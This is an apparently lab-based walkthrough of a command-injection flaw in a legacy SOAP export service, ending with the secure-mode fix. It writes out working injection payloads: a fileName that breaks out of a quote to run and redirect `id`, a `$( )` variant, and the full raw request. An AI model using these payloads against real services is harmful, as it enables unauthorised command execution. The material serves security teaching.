# Walkthrough — Legacy agent service: an export behind its SOAPAction

**Account:** `marcus.chen` (Operator) · **API:** SOAP 1.1, `http://127.0.0.1:8480/soap/CheckHistory` ·
**Worker:** `history-agent-01` (Alpine, `/bin/sh` = BusyBox ash)

## 1. Read the WSDL

1. Copy your API key from **Developers** and fetch the WSDL:

   ```bash
   export NEXAOPS_API_KEY=nxo_live_...
   export NX=http://127.0.0.1:8480
   curl -s "$NX/soap/CheckHistory?wsdl"
   ```

   Two operations, `ExportHistory(hostName, fileName)` and `GetExport(fileName)`, each with its own
   `soapAction` in the binding. The documentation says the service routes requests **by their SOAPAction header**.

2. A helper that wraps a body in an envelope with your UsernameToken and posts it with a given action:

   ```bash
   soap() {   # soap <operation> <body xml>
     curl -s -H 'Content-Type: text/xml; charset=utf-8' \
       -H "SOAPAction: \"urn:nexaops:agent:history:v1/$1\"" --data-binary @- "$NX/soap/CheckHistory" <<EOF
   <soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="urn:nexaops:agent:history:v1">
     <soapenv:Header>
       <wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd">
         <wsse:UsernameToken><wsse:Username>marcus.chen</wsse:Username>
           <wsse:Password Type="PasswordText">$NEXAOPS_API_KEY</wsse:Password></wsse:UsernameToken>
       </wsse:Security>
     </soapenv:Header>
     <soapenv:Body>$2</soapenv:Body>
   </soapenv:Envelope>
   EOF
   }
   ```

## 2. Use the service normally

3. ```bash
   soap ExportHistory '<t:ExportHistory><hostName>db-01</hostName><fileName>db-01-today.txt</fileName></t:ExportHistory>'
   soap GetExport '<t:GetExport><fileName>db-01-today.txt</fileName></t:GetExport>'
   ```

   The first answer has `<entries>28</entries>`; the second returns the file in `<content>`.

4. Send the same body without the header (`-H 'SOAPAction:'`) or with another action: the answer is a
   `soap:Client` fault, "No operation is bound to SOAPAction …". The body element does not choose the
   operation here — the header does.

5. Try names: `report.sh` is refused ("fileName must end in .txt or .csv."), but the check reads only the end of
   the name.

## 3. Redirect a command's output into the export folder

The service writes the export with a command line like
`grep "^db-01.nexaops.internal," data/history.csv | awk … > "exports/<fileName>"`.

6. Close the quote, run `id`, append its output to a file in the export folder, and end with `.txt` so the
   suffix check passes:

   ```bash
   soap ExportHistory '<t:ExportHistory><hostName>db-01</hostName><fileName>proof.txt"; id &gt;&gt; "exports/proof.txt</fileName></t:ExportHistory>'
   ```

   (`>` may be written `&gt;` in XML text; the service sees `proof.txt"; id >> "exports/proof.txt`.) The answer
   is an ordinary `ExportHistoryResponse`: the output of `id` went into the file, not into the response.

7. Read it back:

   ```bash
   soap GetExport '<t:GetExport><fileName>proof.txt</fileName></t:GetExport>'
   ```

   `<content>` ends with `uid=10001(svc-agent) gid=10001(svc-agent) …`. This solves the lab.

   `x$(id &gt; exports/sub.txt).txt` works as well: `$( )` runs even inside the double quotes.

The export request as raw HTTP:

```http
POST /soap/CheckHistory HTTP/1.1
Host: 127.0.0.1:8480
Content-Type: text/xml; charset=utf-8
SOAPAction: "urn:nexaops:agent:history:v1/ExportHistory"

<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:t="urn:nexaops:agent:history:v1"><soapenv:Header><wsse:Security xmlns:wsse="http://docs.oasis-open.org/wss/2004/01/oasis-200401-wss-wssecurity-secext-1.0.xsd"><wsse:UsernameToken><wsse:Username>marcus.chen</wsse:Username><wsse:Password Type="PasswordText">nxo_live_...</wsse:Password></wsse:UsernameToken></wsse:Security></soapenv:Header><soapenv:Body><t:ExportHistory><hostName>db-01</hostName><fileName>proof.txt"; id &gt;&gt; "exports/proof.txt</fileName></t:ExportHistory></soapenv:Body></soapenv:Envelope>
```

Then the same envelope with `SOAPAction: "urn:nexaops:agent:history:v1/GetExport"` and
`<t:GetExport><fileName>proof.txt</fileName></t:GetExport>` in the body.

## How completion is detected

The worker marks the lab solved when `GetExport` returns a file whose content holds `id` output
(`uid=<number>(`) **and** its audit wrapper recorded `id` running inside an `ExportHistory` operation in
vulnerable mode. A file that merely contains the text `uid=…` does not count.

## Try it in secure mode

1. In the Academy, switch **Implementation** to **Secure**.
2. `db-01-today.txt` still exports and downloads.
3. The payload now gets a `soap:Client` fault: `fileName may only contain letters, digits, dots, dashes and
   underscores, and end in .txt or .csv.`, and `GetExport` of `proof.txt` answers `Export file not found.`

## Why the fix works

```python
if not NAME_RE.fullmatch(name):                 # [A-Za-z0-9][A-Za-z0-9._-]{0,80}\.(txt|csv), the whole name
    raise UserError(NAME_RULE)
lines = [FORMAT % (...) for row in history if row.host == host]   # the export built in Python
os.replace(tmp, exports / name)                                   # written by the service, no shell
```

The export no longer goes through a command line at all, so there is nothing for a quote to break out of.
